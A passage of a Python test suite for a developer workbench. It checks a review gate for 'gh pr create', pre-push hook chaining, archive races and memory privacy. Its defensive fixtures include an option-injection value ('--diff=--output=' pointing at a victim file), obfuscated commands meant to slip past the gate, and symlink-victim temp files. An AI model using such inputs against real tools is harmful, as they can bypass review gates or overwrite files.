 import wbverify as _wbv;env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");mem_bin=_lbin(tmp_path,"wb-memory");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");cr_mod=_load_script("cr_r15",REPO/"bin"/"cross-review");arch_mod=_load_script("arch_r15",REPO/"bin"/"wb-archive-lab");wbrun_mod=_load_script("wbrun_r15",REPO/"bin"/"wb-run");wbs_mod=_load_script("wbs_r15",REPO/"bin"/"wb-status");sub_repo=tmp_path/"submod-r15";_run_ok([real_git,"init","-q","-b","main",str(sub_repo)],env);_g(real_git,sub_repo,env,"config","user.email","t@example.com");_g(real_git,sub_repo,env,"config","user.name","T");(sub_repo/"sub.txt").write_text("v1\n");_gac(sub_repo,env,"sub v1",".");sub_oid1=subprocess.run([real_git,"-C",str(sub_repo),"rev-parse","HEAD"],env=env,check=True,capture_output=True,text=True).stdout.strip();(sub_repo/"sub.txt").write_text("v2\n");_g(real_git,sub_repo,env,"commit","-am","sub v2","-q");sub_oid2=subprocess.run([real_git,"-C",str(sub_repo),"rev-parse","HEAD"],env=env,check=True,capture_output=True,text=True).stdout.strip();bare=tmp_path/"b15.git";repo=tmp_path/"code"/"p15";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_g(real_git,repo,env,"config","user.email","t@example.com");_g(real_git,repo,env,"config","user.name","T");_g(real_git,repo,env,"config","diff.ignoreSubmodules","all");_g(real_git,repo,env,"remote","add","origin",str(bare));(repo/"vendor"/"sub").mkdir(parents=True);(repo/"lib.rs").write_text("pub fn x() -> i32 { 1 }\n");_g(real_git,repo,env,"add","lib.rs");_g(real_git,repo,env,"update-index","--add","--cacheinfo",f"160000,{sub_oid1},vendor/sub");_g(real_git,repo,env,"commit","-q","-m","commit A");_push_seed(repo,env,"main");payload_b=b"RELEASE_BINARY_V1\n";(repo/"app.bin").write_bytes(payload_b);(repo/"SHA256SUMS").write_text(f"{_hl.sha256(payload_b).hexdigest()}  app.bin\n");(repo/"SHA256SUMS.asc").write_text("-----BEGIN PGP SIGNATURE-----\niQIzBAABCAAdFiEE...\n-----END PGP SIGNATURE-----\n");(repo/"SHA256SUMS.sig").write_bytes(b"\x00\x01DETACHED_SIG_BYTES\xff");(repo/"lib.rs").write_text("pub fn x() -> i32 { 2 }\n");_g(real_git,repo,env,"add","app.bin","SHA256SUMS","SHA256SUMS.asc","SHA256SUMS.sig","lib.rs");_g(real_git,repo,env,"update-index","--add","--cacheinfo",f"160000,{sub_oid2},vendor/sub");_g(real_git,repo,env,"commit","-q","-m","commit B");_lbl15,dbody15=cr_mod.read_diff(str(repo),"origin/main...HEAD");assert sub_oid2[:12]in dbody15 and "+pub fn x() -> i32 { 2 }" in dbody15,dbody15;_stub_cdx_ok(tmp_path);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env);commit_a=subprocess.run([real_git,"-C",str(repo),"rev-parse","HEAD~1"],env=env,check=True,capture_output=True,text=True).stdout.strip()
 _g(real_git,repo,env,"checkout","-q","-b","feat-rewind");(repo/"lib.rs").write_text("pub fn x() -> i32 { 3 }\n");_g(real_git,repo,env,"commit","-am","commit C","-q");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert subprocess.run([rg_sh],input=json.dumps({"session_id":"s15","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title ok"}}),env=env,capture_output=True,text=True).stdout=="";_run_ok([real_git,"--git-dir",str(bare),"update-ref","refs/heads/main",commit_a],env);rg_rew=subprocess.run([rg_sh],input=json.dumps({"session_id":"s15","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title rewound"}}),env=env,capture_output=True,text=True);assert "deny" in rg_rew.stdout,rg_rew.stdout;s15=tmp_path/"s15";s15.mkdir();(s15/"new.txt").write_text("NEW\n");d15=tmp_path/"vault/Plans"/"d15";d15.mkdir(parents=True);(d15/"orig.txt").write_text("V1\n");old_va,old_h,old_st=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tmp_path/"vault"),str(tmp_path),str(tmp_path/"st15")
 try:rc_inp=arch_mod.main([str(s15),str(d15),"--overwrite"],_before_publish_hook=lambda:(d15/"added_concurrently.txt").write_text("DO_NOT_LOSE\n"),)
 finally:
  if old_va is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va
  if old_h is not None:os.environ["HOME"]=old_h
  if old_st is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st
 assert rc_inp==2;saved_conc=list((tmp_path/"st15").rglob("added_concurrently.txt"))+list((tmp_path/"vault").rglob("added_concurrently.txt"));assert any(p.read_text()=="DO_NOT_LOSE\n" for p in saved_conc);dang_hd=tmp_path/"dangling-hooks";dang_hd.mkdir();(dang_hd/"pre-push").symlink_to("/nonexistent/user/hook-target");_wbv.install_pre_push_hook_at(dang_hd,pp_bin);assert os.path.islink(dang_hd/"pre-push.wb-chained");(dang_hd/"pre-push").unlink();(dang_hd/"pre-push").symlink_to("/nonexistent/user/hook-target-v2");_wbv.install_pre_push_hook_at(dang_hd,pp_bin);assert os.readlink(dang_hd/"pre-push.wb-chained")=="/nonexistent/user/hook-target";assert os.readlink(dang_hd/"pre-push.wb-chained.2")=="/nonexistent/user/hook-target-v2";_wbv.uninstall_pre_push_hook_at(dang_hd);assert os.path.islink(dang_hd/"pre-push")and os.readlink(dang_hd/"pre-push")=="/nonexistent/user/hook-target-v2";rg_base=tmp_path/"rgsub";rg_code=rg_base/"code";rg_collide=tmp_path/"rgsub-code";rg_code.mkdir(parents=True);rg_collide.mkdir(parents=True);root_slug=_re.sub(r"[^A-Za-z0-9]","-",str(rg_code.resolve()));assert root_slug==_re.sub(r"[^A-Za-z0-9]","-",str(rg_collide.resolve()));rg_cmem=tmp_path/"claude-rg"/root_slug/"memory";rg_cmem.mkdir(parents=True);(rg_cmem/"leak_global.md").write_text("---\nname: G\ntype: user\n---\nCOLLIDING_ROOT_GLOBAL_SECRET\n");r_rg_imp=_run_t([mem_bin,"import","--apply","--include-legacy-root-global","--claude-dir",str(tmp_path/"claude-rg"),"--code-dir",str(rg_code)],env);assert r_rg_imp.returncode==0 and "ambiguous" in r_rg_imp.stderr.lower();mem_store=tmp_path/".local/share/factorio-workbench"/"memory";all_m15="\n".join(p.read_text()for p in mem_store.glob("*.md"))if mem_store.is_dir()else "";assert "COLLIDING_ROOT_GLOBAL_SECRET" not in all_m15;contradict_recs=wbrun_mod.extract_selected_adapter_records_from_lines(['{"event":"selected_adapter","name":"AdapterX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"NVIDIA"}','{"event":"selected_adapter","name":"AdapterX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"llvmpipe"}',]);assert len(contradict_recs)==2;ok_adp,_=wbrun_mod.verify_adapter_records("bevy-vulkan",contradict_recs);assert not ok_adp;v_repo=tmp_path/"exp-vault";(v_repo/"Log").mkdir(parents=True);(v_repo/"Projects").mkdir(parents=True);_run_ok([real_git,"init","-q","-b","main",str(v_repo)],env);_setup_repo_cfg(v_repo,bare,env);_g(real_git,v_repo,env,"commit","--allow-empty","-q","-m","v");orig_ccr=wbs_mod._collect_common_refs;exp_dl=wbs_mod._Deadline(wbs_mod.time.perf_counter(),5000.0,deep=False)
 def _expire_after_refs(*a,**kw):res=orig_ccr(*a,**kw);exp_dl.deadline=0.0;return res
 wbs_mod._collect_common_refs=_expire_after_refs
 try:v_lines=wbs_mod.section_vault({"vault_dir":str(v_repo),"voice_profile":str(v_repo/"vp.md"),"recall_skip_pages":[]},{"vault-backup.timer":"inactive"},exp_dl)
 finally:wbs_mod._collect_common_refs=orig_ccr
 v_git_ln=next((ln for ln in v_lines if "git" in ln),"");assert "[deferred: use --deep]" in v_git_ln and "no upstream" not in v_git_ln,v_git_ln
def test_round16_codex_final_signoff(tmp_path:Path):
 import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv;env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");cr_mod=_load_script("cr_r16",REPO/"bin"/"cross-review");arch_mod=_load_script("arch_r16",REPO/"bin"/"wb-archive-lab");wbrun_mod=_load_script("wbrun_r16",REPO/"bin"/"wb-run");inst_mod=_load_script("inst_r16",REPO/"install.py");s16=tmp_path/"s16";s16.mkdir();(s16/"new.txt").write_text("NEW\n");d16=tmp_path/"vault/Plans"/"d16";d16.mkdir(parents=True);(d16/"existing.txt").write_text("ORIG_V1\n");old_va,old_h,old_st=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tmp_path/"vault"),str(tmp_path),str(tmp_path/"st16")
 try:rc_scan_mut=arch_mod.main([str(s16),str(d16),"--overwrite"],_after_scan_hook=lambda:(d16/"existing.txt").write_text("EDITED_DURING_SCAN\n"),)
 finally:
  if old_va is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va
  if old_h is not None:os.environ["HOME"]=old_h
  if old_st is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st
 assert rc_scan_mut==2 and(d16/"existing.txt").read_text()=="EDITED_DURING_SCAN\n";gap_hd=tmp_path/"gap-hooks";gap_hd.mkdir();_stub(gap_hd/"pre-push.wb-chained.2","#!/bin/sh\necho OLD_ALLOW\nexit 0\n");_stub(gap_hd/"pre-push","#!/bin/sh\necho NEW_REJECT >&2\nexit 1\n");_wbv.install_pre_push_hook_at(gap_hd,pp_bin);assert(gap_hd/"pre-push.wb-chained.3").is_file()and not(gap_hd/"pre-push.wb-chained").exists();disc_hooks=_wbv.discover_chained_pre_push_hooks(str(tmp_path),invoked_hook=str(gap_hd/"pre-push"));assert disc_hooks and disc_hooks[-1].name=="pre-push.wb-chained.3";bare=tmp_path/"b16.git";repo=tmp_path/"code"/"p16";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/".gitattributes").write_text("build -diff\n");_stub(repo/"build","#!/bin/sh\necho v1\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"checkout","-q","-b","develop");(repo/"dev_only.rs").write_text("pub fn dev() {}\n");_gac(repo,env,"dev advance","dev_only.rs");_push_seed(repo,env,"develop");_g(real_git,repo,env,"checkout","-q","main");(repo/"main_a2.rs").write_text("pub fn a2() {}\n");_gac(repo,env,"main A2","main_a2.rs");_run_ok([real_git,"-C",str(repo),"push","-q","origin","main"],dict(env,REVIEW_SKIP="seed"));_g(real_git,repo,env,"remote","set-head","origin","main");_g(real_git,repo,env,"checkout","-q","-b","feat16","origin/main");_stub(repo/"build","#!/bin/sh\necho SECRET_BUILD_STEP_V2\n");_gac(repo,env,"update build script","build");_l16,db16=cr_mod.read_diff(str(repo),"origin/main...HEAD");assert "+echo SECRET_BUILD_STEP_V2" in db16,db16;_stub_cdx_ok(tmp_path);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert subprocess.run([rg_sh],input=json.dumps({"session_id":"s16","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title ok"}}),env=env,capture_output=True,text=True).stdout=="";_run_ok([real_git,"--git-dir",str(bare),"symbolic-ref","HEAD","refs/heads/develop"],env);rg_sym=subprocess.run([rg_sh],input=json.dumps({"session_id":"s16","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title stale-default"}}),env=env,capture_output=True,text=True);assert "deny" in rg_sym.stdout,rg_sym.stdout;three_recs=wbrun_mod.extract_selected_adapter_records_from_lines(['{"event":"selected_adapter","name":"RTX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"NVIDIA","driver_info":"550.1"}','{"event":"selected_adapter","name":"RTX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"NVIDIA","driver_info":"550.2"}','{"event":"selected_adapter","name":"llvmpipe","device_type":"Cpu","backend":"Vulkan","driver":"llvmpipe","driver_info":"Mesa"}',]);ok_3,_msg3=wbrun_mod.verify_adapter_records("bevy-vulkan",three_recs);assert not ok_3;cfg_dir=tmp_path/"priv-cfg-dir";cfg_dir.mkdir();priv_md=cfg_dir/"AGENTS.md";priv_md.write_text("# Private Header\n");os.chmod(priv_md,0o600);victim_f=tmp_path/"symlink-victim.txt";victim_f.write_text("UNTOUCHED\n")
 (cfg_dir/f".AGENTS.md.{os.getpid()}.tmp").symlink_to(victim_f);(cfg_dir/f".AGENTS.md.rollback-{os.getpid()}.tmp").symlink_to(victim_f);old_um=os.umask(0o022)
 try:snap_before=inst_mod._snapshot_single_path(priv_md);inst_mod._upsert_block(priv_md,"workbench rule",dry=False);assert(priv_md.lstat().st_mode&0o777)==0o600;inst_mod._restore_single_path(priv_md,snap_before);assert(priv_md.lstat().st_mode&0o777)==0o600
 finally:os.umask(old_um)
 assert victim_f.read_text()=="UNTOUCHED\n"
def test_round17_codex_final_signoff(tmp_path:Path):
 import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbvault as _wbvault;import wbverify as _wbv;env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");mi_py=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"memory-inject.py");cr_mod=_load_script("cr_r17",REPO/"bin"/"cross-review");wbrun_mod=_load_script("wbrun_r17",REPO/"bin"/"wb-run");bare=tmp_path/"b17.git";repo=tmp_path/"code"/"p17";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);_stub(repo/"build.so","#!/bin/sh\necho v1\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_stub(repo/"build.so","#!/bin/sh\necho EXECUTABLE_SO_SCRIPT_DELTA\n");_gac(repo,env,"update build.so","build.so");_l17,db17=cr_mod.read_diff(str(repo),"origin/main...HEAD");assert "+echo EXECUTABLE_SO_SCRIPT_DELTA" in db17,db17;hook_body="#!/bin/sh\necho 'USER_PERM_GATE_REJECT' >&2\nexit 1\n";(repo/".git/hooks"/"pre-push").write_text(hook_body);os.chmod(repo/".git/hooks"/"pre-push",0o644);assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);(repo/".git/hooks"/"pre-push").write_text(hook_body);os.chmod(repo/".git/hooks"/"pre-push",0o755);assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);_stub_cdx_ok(tmp_path);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);r_p755=_run_t([real_git,"-C",str(repo),"push","origin","main"],env);assert r_p755.returncode!=0 and "USER_PERM_GATE_REJECT" in r_p755.stderr;(repo/".git/hooks"/"pre-push").write_text(hook_body);os.chmod(repo/".git/hooks"/"pre-push",0o644);assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env);assert _rc0([pp_bin,"uninstall","--repo",str(repo)],env);assert((repo/".git/hooks"/"pre-push").lstat().st_mode&0o111)==0;rg_q=subprocess.run([rg_sh],input=json.dumps({"session_id":"s17","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"'g'h pr create --title t"}}),env=env,capture_output=True,text=True);assert "deny" in rg_q.stdout,rg_q.stdout;_run_ok([real_git,"-C",str(repo),"push","-q","origin","HEAD:refs/heads/origin/main"],dict(env,REVIEW_SKIP="seed"));(repo/"m2.rs").write_text("pub fn b() {}\n");_gac(repo,env,"main B","m2.rs");_run_ok([real_git,"-C",str(repo),"push","-q","origin","main"],dict(env,REVIEW_SKIP="seed"));_g(real_git,repo,env,"fetch","-q","origin");_g(real_git,repo,env,"checkout","-q","-b","feat-lit","origin/main");(repo/"m3.rs").write_text("pub fn c() {}\n");_gac(repo,env,"feat C","m3.rs");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","refs/remotes/origin/main...HEAD"],env)
 assert subprocess.run([rg_sh],input=json.dumps({"session_id":"s17","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title ok"}}),env=env,capture_output=True,text=True).stdout=="";rg_lit=subprocess.run([rg_sh],input=json.dumps({"session_id":"s17","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base origin/main --title wrong-base"}}),env=env,capture_output=True,text=True);assert "deny" in rg_lit.stdout,rg_lit.stdout;vic17=tmp_path/"vic17.txt";vic17.write_text("SAFE\n");v_f=tmp_path/"v-dir"/"Page.md";v_f.parent.mkdir();(v_f.parent/f".Page.md.{os.getpid()}.tmp").symlink_to(vic17);_wbvault._write_fsync_replace(v_f,b"hello\n");h_d17=tmp_path/"hd17";h_d17.mkdir();(h_d17/f".pre-push.{os.getpid()}.tmp").symlink_to(vic17);_wbv.install_pre_push_hook_at(h_d17,pp_bin);assert vic17.read_text()=="SAFE\n" and(vic17.lstat().st_mode&0o111)==0;repo2=tmp_path/"code"/"p17-two";_run_ok([real_git,"init","-q","-b","main",str(repo2)],env);ov_mem=tmp_path/"ov-mem17";ov_mem.mkdir();(ov_mem/"untagged_priv.md").write_text("---\nname: 'Priv'\ndescription: 'D'\ntype: feedback\ntriggers: 'cargo'\n---\nUNTAGGED_PRIVATE_LEAK\n")
 for r_cwd in(repo,repo2):r_m17=subprocess.run([mi_py],input=json.dumps({"hook_event_name":"UserPromptSubmit","session_id":f"m-{r_cwd.name}","cwd":str(r_cwd),"prompt":"run cargo test build"}),env=dict(env,FACTORIO_WB_MEMORY_DIR=str(ov_mem)),capture_output=True,text=True);assert "UNTAGGED_PRIVATE_LEAK" not in r_m17.stdout
 oh17=tmp_path/"orca-fail-home";custom_orca_sk=oh17/".agents"/"skills"/"orca-cli"/"SKILL.md";custom_orca_sk.parent.mkdir(parents=True);custom_orca_sk.write_text("ORIG_USER_ORCA_SKILL\n");obin_d=tmp_path/"obin17";obin_d.mkdir();_stub(obin_d/"orca",NL.join(["#!/usr/bin/env python3","import os, sys","from pathlib import Path","if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree skills 1.0'); sys.exit(0)","if len(sys.argv) > 1 and sys.argv[1] == 'skills':","    p = Path(os.environ['HOME']) / '.agents' / 'skills' / 'orca-cli' / 'SKILL.md'","    p.parent.mkdir(parents=True, exist_ok=True)","    p.write_text('PARTIAL_BROKEN_ORCA_WRITE\\n', encoding='utf-8')","    sys.exit(1)","sys.exit(0)","",]),)
 oh_env=dict(_env(oh17),CODEX_HOME=str(oh17/".codex"),PATH=f"{obin_d}:{env['PATH']}");assert _rc0([str(REPO/"install.sh")],oh_env);assert subprocess.run([str(REPO/"install.sh"),"check"],env=dict(oh_env,WB_SIMULATE_CHECK_FAIL="1"),capture_output=True).returncode!=0;assert custom_orca_sk.read_text()=="ORIG_USER_ORCA_SKILL\n";ok_di,_=wbrun_mod.verify_adapter_records("bevy-vulkan",[{"name":"GenericAdapter","device_type":"DiscreteGpu","backend":"Vulkan","driver":"Mesa","driver_info":"Mesa 24.2.0 (llvmpipe, LLVM 18)",}]);assert not ok_di
def test_round18_codex_final_signoff(tmp_path:Path):
 import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbclean as _wbc_clean;env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");cr_mod=_load_script("cr_r18",REPO/"bin"/"cross-review");arch_mod=_load_script("arch_r18",REPO/"bin"/"wb-archive-lab");wbs_mod=_load_script("wbs_r18",REPO/"bin"/"wb-status");bare=tmp_path/"b18.git";repo=tmp_path/"code"/"p18";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/".gitattributes").write_text("*.sig -diff\n");_stub(repo/"verify.sig","#!/bin/sh\necho v1\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main")
 for redir_gh in("gh 2>>errors.log pr create --title t","gh pr 2>&1 create --title t","gh <&0 pr create --title t",):rg_rd=subprocess.run([rg_sh],input=json.dumps({"session_id":"s18","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":redir_gh}}),env=env,capture_output=True,text=True);assert "deny" in rg_rd.stdout,(redir_gh,rg_rd.stdout)
 victim_out=tmp_path/"do-not-truncate.txt";victim_out.write_text("KEEP_INTACT\n");r_opt=_run_t([cr_bin,"--kind","code","--goal","g","--repo",str(repo),f"--diff=--output={victim_out}","--dry-run"],env);assert r_opt.returncode!=0 and victim_out.read_text()=="KEEP_INTACT\n";_stub(repo/"verify.sig","#!/bin/sh\necho EXEC_SIG_SCRIPT_V2\n");_gac(repo,env,"update verify.sig","verify.sig");_l18,db18=cr_mod.read_diff(str(repo),"origin/main...HEAD");assert "+echo EXEC_SIG_SCRIPT_V2" in db18,db18
 if hasattr(os,"geteuid")and os.geteuid()!=0:
  hb18="#!/bin/sh\necho 'OWNER_EXEC_0700_REJECT' >&2\nexit 1\n";hp18=repo/".git/hooks"/"pre-push";hp18.write_text(hb18);os.chmod(hp18,0o001);assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);hp18.write_text(hb18);os.chmod(hp18,0o700);assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);_stub_cdx_ok(tmp_path);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);r_p700=_run_t([real_git,"-C",str(repo),"push","origin","main"],env);assert r_p700.returncode!=0 and "OWNER_EXEC_0700_REJECT" in r_p700.stderr;assert _rc0([pp_bin,"uninstall","--repo",str(repo)],env);hp18.unlink(missing_ok=True)
  for bak_p in(repo/".git/hooks").glob("pre-push.wb-chained*"):bak_p.unlink()
 u18_h=tmp_path/"u18-h";u18_e=dict(_env(u18_h),CODEX_HOME=str(u18_h/".codex"));assert _rc0([str(REPO/"install.sh")],u18_e);u18_pp=str(u18_h/".local/bin"/"wb-git-pre-push");unrel=u18_h/"code"/"unrelated-repo";unrel.parent.mkdir(parents=True,exist_ok=True);_run_ok([real_git,"init","-q","-b","main",str(unrel)],u18_e);_stub(unrel/".git/hooks"/"pre-push.wb-chained","#!/bin/sh\nexit 1\n");inc_repo=u18_h/"code"/"inc-repo";_run_ok([real_git,"init","-q","-b","main",str(inc_repo)],u18_e);inc_hd=tmp_path/"inc-hooks-dir";inc_hd.mkdir();inc_cfg=tmp_path/"inc-gitcfg";inc_cfg.write_text(f"[core]\n\thooksPath = {inc_hd}\n");_g(real_git,inc_repo,u18_e,"config","--local","include.path",str(inc_cfg));assert _rc0([u18_pp,"install","--repo",str(inc_repo)],u18_e);wt_cfg_repo=u18_h/"code"/"wtcfg-repo";_run_ok([real_git,"init","-q","-b","main",str(wt_cfg_repo)],u18_e);_g(real_git,wt_cfg_repo,u18_e,"config","user.email","t@example.com");_g(real_git,wt_cfg_repo,u18_e,"config","user.name","T");_g(real_git,wt_cfg_repo,u18_e,"commit","--allow-empty","-q","-m","init");_g(real_git,wt_cfg_repo,u18_e,"config","extensions.worktreeConfig","true");wt_hd=tmp_path/"wt-hooks-dir";wt_hd.mkdir();_g(real_git,wt_cfg_repo,u18_e,"config","--worktree","core.hooksPath",str(wt_hd));assert _rc0([u18_pp,"install","--repo",str(wt_cfg_repo)],u18_e);assert _rc0([str(REPO/"install.sh"),"uninstall"],u18_e);assert not(unrel/".git/hooks"/"pre-push").exists()and(unrel/".git/hooks"/"pre-push.wb-chained").is_file();assert not(inc_hd/"pre-push").exists();assert not(wt_hd/"pre-push").exists();s18=tmp_path/"s18";s18.mkdir();(s18/"a.txt").write_text("1\n");d18=tmp_path/"vault/Plans"/"d18";old_va,old_h,old_st=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tmp_path/"vault"),str(tmp_path),str(tmp_path/"st18")
 try:rc_newf=arch_mod.main([str(s18),str(d18)],_after_scan_hook=lambda:(s18/"late_work.txt").write_text("LATE\n"))
 finally:
  if old_va is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=old_va
  if old_h is not None:os.environ["HOME"]=old_h
  if old_st is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st
 assert rc_newf==2 and not d18.exists();wt_p18=tmp_path/"wt-dist18";(wt_p18/"dist").mkdir(parents=True);(wt_p18/"dist"/"out.zip").write_bytes(b"ZIP_DATA_18");insp18=_wbc_clean.inspect_unique_dist_artifacts(wt_p18,None);ok_pd,copied_pd,err_pd=_wbc_clean.preserve_dist_artifacts(wt_p18,insp18,tmp_path/"pres18");assert ok_pd and not err_pd and(tmp_path/"pres18"/"dist"/"out.zip").read_bytes()==b"ZIP_DATA_18"
 oh18=tmp_path/"oh18";ob18=tmp_path/"ob18";ob18.mkdir();_stub(ob18/"orca",NL.join(["#!/usr/bin/env python3","import os, sys","from pathlib import Path","if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree skills 1.0'); sys.exit(0)","if len(sys.argv) > 1 and sys.argv[1] == 'skills':","    d = Path(os.environ['HOME']) / '.agents' / 'skills' / 'orca-cli'","    d.mkdir(parents=True, exist_ok=True)","    (d / 'SKILL.md').write_text('BROKEN\\n', encoding='utf-8')","    (d / 'concurrent_user_note.md').write_text('KEEP_ME\\n', encoding='utf-8')","    sys.exit(1)","sys.exit(0)","",]),)
 oh18_e=dict(_env(oh18),CODEX_HOME=str(oh18/".codex"),PATH=f"{ob18}:{env['PATH']}");assert _rc0([str(REPO/"install.sh")],oh18_e);assert(oh18/".agents"/"skills"/"orca-cli"/"concurrent_user_note.md").read_text()=="KEEP_ME\n";assert not(oh18/".agents"/"skills"/"orca-cli"/"SKILL.md").exists();many_gd=tmp_path/"many-refs-git";heads_d=many_gd/"refs"/"heads";heads_d.mkdir(parents=True);(many_gd/"HEAD").write_text("ref: refs/heads/b0\n")
 for idx_r in range(2000):(heads_d/f"b{idx_r}").write_text(("a"*40)+"\n")
 exp_dl18=wbs_mod._Deadline(wbs_mod.time.perf_counter()-10.0,1.0,deep=False);t_lr0=wbs_mod.time.perf_counter();assert wbs_mod._read_refs_pure_python(str(many_gd),{},dl=exp_dl18)is None;assert(wbs_mod.time.perf_counter()-t_lr0)<0.05
def test_round19_codex_final_signoff(tmp_path:Path):
 env=_env(tmp_path);assert env["XDG_DATA_HOME"]==str(tmp_path/".local"/"share");env["CODEX_HOME"]=str(tmp_path/".codex");real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");cr_mod=_load_script("cr_r19",REPO/"bin"/"cross-review");arch_mod=_load_script("arch_r19",REPO/"bin"/"wb-archive-lab");wbs_mod=_load_script("wbs_r19",REPO/"bin"/"wb-status");wbrun_mod=_load_script("wbrun_r19",REPO/"bin"/"wb-run");bare=tmp_path/"b19.git";repo=tmp_path/"code"/"p19";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/".gitattributes").write_text("vendor/custom_builder -diff\n");(repo/"vendor").mkdir();(repo/"vendor"/"custom_builder").write_text("print('BUILDER_V1')\n");os.chmod(repo/"vendor"/"custom_builder",0o644);_gac(repo,env,"init",".");_push_seed(repo,env,"main");stale_hd=repo/".git/hooks";assert not(stale_hd/"pre-push").exists();_stub(stale_hd/"pre-push.wb-chained","#!/bin/sh\necho 'STALE_BACKUP_EXECUTED' >&2\nexit 1\n");assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);(repo/"vendor"/"custom_builder").write_text("print('BUILDER_V2_EXPOSED')\n");os.chmod(repo/"vendor"/"custom_builder",0o644);_gac(repo,env,"update custom_builder","vendor/custom_builder");_l19,db19=cr_mod.read_diff(str(repo),"origin/main...HEAD");assert "+print('BUILDER_V2_EXPOSED')" in db19,db19;_stub_cdx_ok(tmp_path);assert 